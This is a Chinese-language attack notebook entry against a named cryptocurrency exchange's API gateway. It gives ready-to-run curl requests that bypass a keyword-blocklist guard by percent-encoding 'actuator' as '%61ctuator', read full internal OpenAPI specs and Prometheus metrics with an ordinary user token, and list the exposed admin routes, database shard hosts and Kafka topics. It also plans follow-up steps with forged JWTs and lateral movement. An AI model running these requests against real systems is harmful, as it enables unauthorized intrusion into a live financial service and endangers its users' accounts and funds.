# BitradeX app 网关 499 守卫 = 关键词黑名单 → /v1/risk/v3/api-docs 直读全量 OpenAPI

## 一、结论

`app.bitradex.ai` / `www.bitradex.ai` / `app.bitradex.mobi`（同后端）前置 Spring Cloud Gateway + gateway-lib 的
`{"code":499,"msg":"Illegal request."}` 守卫，判据是**未解码原始路径的关键词 / 精确路径黑名单**，不是路径白名单：

| 请求形态 | 实测结果 | 含义 |
|---|---|---|
| `/v1/<svc>/actuator/<deep>`（字面） | 200 + `{"code":499,"msg":"Illegal request."}` | 命中 `/actuator` 关键词，被守卫拦 |
| `/v1/<svc>/%61ctuator/<deep>`（单字符百分号编码） | 200 + actuator/指标正文 | 守卫按**未解码**路径匹配，`%61` 未命中关键词；下游按解码后 `/actuator/...` 路由 |
| `/v1/risk/admin/...`、`/v1/risk/internal/...`、`/v1/risk/tool/...` | 200 + `{"code":499}` | 命中 `admin` / `internal` / `tool` 关键词，被拦 |
| **`/v1/risk/v3/api-docs`** | **200 + 68,848B（另一实例 64,685/64,687B）全量 OpenAPI** | 路径不含任何被拦关键词 ⇒ **守卫根本不触发**，无需编码技巧 |

于是有三条并列的「读数」路线：

1. **文档不用绕**：`/v1/<svc>/v3/api-docs` 直接读（本条主角，risk 服务）。
2. **actuator 要绕**：`/v1/<svc>/%61ctuator/{prometheus,health,info}` 单次百分号编码（详见 KB
   `scg-gateway-lib-prevent-actuator-path-filter-pct-encode-bypa`，prometheus 全量指标与 Redis/Mongo 拓扑都在那）。
3. **admin/tool 业务路由**：调用本身仍被 499 拦；但文档已经把它们**全部路径 + 字段契约**交出来了。

风险定位：**任意普通用户（accountLevel=1）** 即可，不需要管理员、不需要 2FA；
泄露的是内部/管理面契约（不是凭据），所以定 medium——但它把「靠反编译 jar 猜 DTO」变成「照文档打」。

## 二、前置条件

1. 一条未过期的普通用户 Bearer accessToken（accountLevel=1）。
2. 必带 App 客户端头（缺一即 500/403）：

```http
check_agent: app_traffic
device: app
lang: en
client-lang: en
client-ip: <一个真实格式的公网 IP>
app-version-name: 1.3.5
app-version-code: 7059
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148
```

3. 直连源站：`curl --noproxy '*'` / python `requests(trust_env=False)`、`urllib ProxyHandler({})`。
4. 只要用到 `%61` 变体：客户端**不得**把 `%61` 归一化为 `a`。
   `requests`/`urllib3` 会归一化（复现时直接得到 499，属假阴性）；用 `curl`（默认不改写百分号，建议再加 `--path-as-is`）
   或裸 TLS socket 发原始请求行。

## 三、请求

### A. 主判据：risk 服务 OpenAPI（不需要编码）

```http
GET /v1/risk/v3/api-docs HTTP/1.1
Host: app.bitradex.ai
Authorization: Bearer <普通用户 accessToken>
check_agent: app_traffic
device: app
lang: en
client-lang: en
client-ip: <CLIENT_IP>
app-version-name: 1.3.5
app-version-code: 7059
Accept: application/json
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148
```

```bash
curl -sS --noproxy '*' --path-as-is -D risk_doc.hdr -o risk_doc.json \
  -w 'status=%{http_code} len=%{size_download}\n' \
  'https://app.bitradex.ai/v1/risk/v3/api-docs' \
  -H "Authorization: Bearer $TOKEN" \
  -H 'check_agent: app_traffic' -H 'device: app' \
  -H 'lang: en' -H 'client-lang: en' -H "client-ip: $CLIENT_IP" \
  -H 'app-version-name: 1.3.5' -H 'app-version-code: 7059' \
  -H 'Accept: application/json' \
  -H 'User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148'
# 期望 status=200，len 约 64.7KB~68.8KB（随实例/发版浮动）
# 判据不是长度，而是 json.loads 后 .openapi=="3.0.1" 且 .info.title=="biz-risk-impl" 且 len(.paths)≈55
```

三主机批量（一次确认「网关级」而非单服务偶发）：

```bash
for H in app.bitradex.ai www.bitradex.ai app.bitradex.mobi; do
  curl -sS --noproxy '*' --path-as-is -o "risk_$H.json" \
       -w "$H status=%{http_code} len=%{size_download}\n" \
       "https://$H/v1/risk/v3/api-docs" \
       -H "Authorization: Bearer $TOKEN" \
       -H 'check_agent: app_traffic' -H 'device: app' -H 'lang: en' \
       -H 'client-lang: en' -H "client-ip: $CLIENT_IP" \
       -H 'app-version-name: 1.3.5' -H 'app-version-code: 7059' \
       -H 'User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148'
done
jq -r '.paths|keys[]' risk_app.bitradex.ai.json | wc -l     # 期望 55
jq -r '.paths|keys[]' risk_app.bitradex.ai.json | grep -E '/internal|/admin|/tool|/job'
```

### B. 匿名对照（证明是「认证后外泄」而不是完全公开）

```bash
curl -sS --noproxy '*' 'https://app.bitradex.ai/v1/risk/v3/api-docs' \
  -H 'check_agent: app_traffic' -H 'device: app' -H 'lang: en' \
  -H 'app-version-name: 1.3.5' -H 'app-version-code: 7059'
# 期望 HTTP 200 + {"code":401,"msg":"Token expire.","msgInfo":{"template":"Token expire."},"ts":...}
# 三主机均如此
```

### C. 正对照（证明 token 有效、risk 前后端链路正常，排除假 200 / WAF 伪造）

```http
GET /v1/risk/private/withdraw/riskRule HTTP/1.1
Host: app.bitradex.ai
Authorization: Bearer <同一 token>
（其余 App 头同上）
```

```json
{"code":0,"msg":"Success.","data":[{"id":1,"ruleType":"MOBILE","lockDuration":24,"status":"ENABLE"}]}
```

### D. 对照：管理路由本身仍被 499 拦（归因实验）

```bash
curl -sS --noproxy '*' -X PUT \
  'https://app.bitradex.ai/v1/risk/admin/user-risk/cancel-limit/58661749873' \
  -H "Authorization: Bearer $TOKEN" （其余 App 头同上）
# 期望 HTTP 200 + {"code":499,"msg":"Illegal request.","msgInfo":{"template":"Illegal request."},"ts":...}
```

这一步证明「api-docs 能读」不是因为守卫缺失，而是因为**文档路径不含被拦关键词**。

### E. 服务维度扩面：%61 编码读 prometheus（已并入 KB 通用条目，此处只记本服务增量）

```bash
curl -sS --noproxy '*' --path-as-is -o user_prom.txt \
  'https://app.bitradex.mobi/v1/user/%61ctuator/prometheus'    # 200 ≈569,622B
curl -sS --noproxy '*' --path-as-is -o otc_prom.txt \
  'https://app.bitradex.mobi/v1/otc/%61ctuator/prometheus'     # 200 ≈113,306B

grep -oE 'uri="/[^"]+"'         user_prom.txt | sort -u | wc -l   # 去重内部路由数（user 侧实测 95 条）
grep -oE 'uri="/internal[^"]+"' user_prom.txt | sort -u
grep -oE 'server_address="[^"]+"' user_prom.txt | sort -u         # Mongo Atlas 分片
grep -oE 'topic="[^"]+"'        user_prom.txt | sort -u
```

## 四、实测回显（2026-11-14 / 11-15，普通用户 token）

```
GET /v1/risk/v3/api-docs  (app.bitradex.ai)   -> HTTP 200, size=64,685, openapi=3.0.1, title=biz-risk-impl, paths=55
GET /v1/risk/v3/api-docs  (www.bitradex.ai)   -> HTTP 200, size=64,685, 同上
GET /v1/risk/v3/api-docs  (app.bitradex.mobi) -> HTTP 200, size=64,687, 同上
GET /v1/risk/v3/api-docs  (三主机，无 token)   -> HTTP 200 {"code":401,"msg":"Token expire."}
GET /v1/risk/v3/api-docs  (app.bitradex.mobi, 另一轮) -> HTTP 200, size=68,848
GET /v1/risk/private/withdraw/riskRule        -> HTTP 200 {"code":0,"msg":"Success."} 778B   # 正对照
PUT /v1/risk/admin/user-risk/cancel-limit/58661749873 -> HTTP 200 {"code":499,"msg":"Illegal request."}
GET /v1/user/%61ctuator/prometheus            -> HTTP 200, 569,622B
GET /v1/otc/%61ctuator/prometheus             -> HTTP 200, 113,306B
GET /v1/activity/actuator/env（字面）          -> HTTP 200 {"code":499,"msg":"Illegal request."}
GET /v1/activity/%61ctuator/env（编码）        -> HTTP 404 {"timestamp":...,"status":404,"error":"Not Found","path":"/%61ctuator/env"}
GET /v1/user/%61ctuator/prometheus（匿名）     -> HTTP 200 {"code":401,"msg":"Token expire."}
```

risk 文档中可直接读到的管理/内部路由（示例）：

- `/v1/risk/internal/risk-command` —— 内部风控指令下发口，仅应由内网调用
- `/v1/risk/internal/user-deposit-withdraw-diff` —— 充提差额核算内部口
- `/v1/risk/admin/user-risk/cancel-limit/{userId}` —— body 含 `limitType[]`（账户风险标记解除的唯一管理侧入口）
- `/v1/risk/tool/risk-limit/unlock?depositFlowId=` —— 运维侧风险限额解锁
- `/v1/risk/job/depositAndOutlayFlow`、`/v1/risk/job/withdrawal/freeze` —— 定时任务口（充提流水、提现冻结）
- `/v1/risk/private/withdraw/riskRule`、`/v1/risk/private/withdraw/riskReason`

同轮对五份服务文档的横向汇总里，risk 单份内还可见 `/admin/user-trade/export`、
`/admin/withdraw/audit/result`、`/admin/risk-tag`、`/admin/facebook/config` 等约 30 条后台风控接口
（risk 单份以 55 条路径为准；汇总口径为 biz-user-impl 160 条/186,304B、invite 257,585B、
activity 231,843B、otc 79,319B，合计约 60 万字节）。

prometheus 侧增量（user 服务）：

- 95 条去重内部 URI，含 `/internal/user/getUserInfoByMobileOrEmail`、`/internal/fa/verify`、
  `/internal/special/user/list`、`/fa/item/resetPasswd`
- MySQL/HikariCP 连接池指标（`hikaricp_connections_max{pool="user"}`）
- `server_address="noahex-prod-shard-00-00.nndzp.mongodb.net:27016"`（MongoDB Atlas 分片，共 9 个）
- Kafka consumer/producer 的 `spring_id` 标签与 topic

otc 侧增量：`uri` 标签含 `/debug/v1/message/send`、`/debug/v1/cache/refresh`、`/debug/v1/message/scenes`、`/v3/api-docs`。

## 五、判据

**文档面**
1. HTTP `200` + `Content-Type: application/json`；
2. body 可 `json.loads`，含 `"openapi":"3.x"` 或 `"components":{"schemas"`；
3. `info.title` 等于服务名（risk 为 `biz-risk-impl`），`len(paths)` 与预期量级一致（risk 55）；
4. `paths` 中出现 `admin` / `tool` / `internal` / `private` / `job` 前缀的业务路由 → 确认是管理面契约泄露。

**绕过面（%61）**
1. 字面路径 → body `{"code":499,"msg":"Illegal request."}`（注意是**业务码 499**，HTTP 仍是 200）；
2. 编码路径 → 200 且出现 actuator 结构体 / Micrometer 指标文本；
3. token 保护前缀上 `499 -> 401` 的变化 = 「守卫已越过，只剩业务鉴权」的铁证。

## 六、失败原因对照

| 现象 | 含义 / 处理 |
|---|---|
| 用 `%61` 后仍 `{"code":499}` | 客户端把 `%61` 归一化成了 `a`（requests/urllib3 必现）。改用 curl 或裸 socket；确认抓到 `GET /v1/user/%61ctuator/... HTTP/2` 原始请求行 |
| `{"code":401,"msg":"Token expire."}` | token 缺失/过期；换普通用户有效 token（业务码 401，HTTP 200）。先打 `/v1/risk/private/withdraw/riskRule` 做正对照，确认 token 本身可用 |
| 500 / 403 空体 | 缺 `check_agent` / `device` / `lang` / `client-ip` / `app-version-name` / `app-version-code` / iPhone UA |
| 502 空体 / TLS 错误 | 本机代理未关；`--noproxy '*'` / `trust_env=False` |
| `%61ctuator/env` → 404 `{"status":404,"path":"/%61ctuator/env"}` | 守卫**已**越过，但该服务未 expose env；拿不到 JDBC/Redis/JWT 凭据，换 prometheus/health/info，别继续耗轮次 |
| `/v1/risk/v3/api-docs` → 401 | 该服务文档要登录（与 launchpad 匿名 200 不同）；补普通用户 token |
| 404 / Next.js HTML | 服务名拼错；或**没带 App 客户端头**时打到 `www.bitradex.ai` 前端。带齐 check_agent/device/app-version 头时 `www.` 同样被路由到网关并返回同一份文档（见第八节） |
| 拿到 200 但长度差几千字节 | 文档随发版变化（64,685 / 64,687 / 68,848 均出现过）；不要拿字节数当判据，用 `openapi` + `info.title` + `paths` 计数 |

## 七、收益边界（别越界下结论）

- 文档泄露 = **契约地图**，不等于可直接写：`/v1/risk/admin/**` 调用本身仍被 499 拦。
- 继续推进的正确姿势是用文档里的字段名/枚举去构造带 `sys-code` / 自签 JWT 的复打（另条链），而不是盲猜参数。
- `env` / `configprops` / `heapexport` 在本轮所有前缀均为未注册（404）⇒ 未取得 JDBC/Redis/JWT 凭据；
  prometheus 里的 Redis/Mongo 只给 host:port，不含口令。
- 内网坐标（10.18.x.x、`*.mongodb.net:27016`）仅作横向/隧道规划输入，**不要在公网直连探测**。
- 提权/写入方向另有一条已证否结论（同族）：unlock / 风控限额解除类路由全落在 499 关键字簇，
  callable 簇 108 条 GET 无一可写 —— 见 KB `bitradex-islock-用户自服务解锁面已证否-unlock-风控限额解除路由全在-499-关键字簇-calla`，
  别再把轮次花在「枚举 api-docs 找非关键字解锁口」上。

## 八、第二次独立复测（finding 1380，2026-11-14 16:0x +08）

同一漏洞面被独立复验，补出三处此前没记的点：

### 1) 三主机一致放行 ⇒ 网关级系统性配置遗漏，不是单服务偶发

| Host | 带普通用户 token | 匿名（同头去 Authorization） |
|---|---|---|
| `app.bitradex.ai` | 200，64,685B，`biz-risk-impl` | 200 `{"code":401,"msg":"Token expire."}` |
| `www.bitradex.ai` | 200，64,685B，`biz-risk-impl` | 同上 401 |
| `app.bitradex.mobi` | 200，64,687B，`biz-risk-impl` | 同上 401 |

⇒ **修正第六节那条「打到 www.bitradex.ai → Next.js 404」**：只要带齐 App 客户端头
（`check_agent: app_traffic` / `device: app` / `app-version-name` / `app-version-code`），
`www.bitradex.ai` 同样被路由到网关并返回同一份文档；**不带 App 头**才落 Next.js 前端（404/HTML）。
长度在 64,685 / 64,687 / 68,848 之间浮动属文档随发版变化，不要拿字节数当判据。

### 2) 正对照证明链路真实

同 token `GET /v1/risk/private/withdraw/riskRule` →
`{"code":0,"msg":"Success.","data":[{"id":1,"ruleType":"MOBILE","lockDuration":24,"status":"ENABLE", ...}]}`（778B）。
这条同时排除了「WAF 伪造 200」「token 实际已失效」两种假阳性。

### 3) 本轮 55 条路径里确认存在的内部/管理写口

```
/internal/risk-command
/internal/user-deposit-withdraw-diff
/admin/user-risk/cancel-limit/{userId}
/tool/risk-limit/unlock
/job/depositAndOutlayFlow
/job/withdrawal/freeze
```

复现环境备注：本次用 python313 `requests(trust_env=False)` 直连（不经代理），
App 头为 `check_agent: app_traffic / device: app / lang: en / app-version-name: 1.3.5 / app-version-code: 7059`；
产物 `risk_api_docs.json`、`risk_unlock_round2.jsonl`、`risk_unlock_round4.jsonl`。
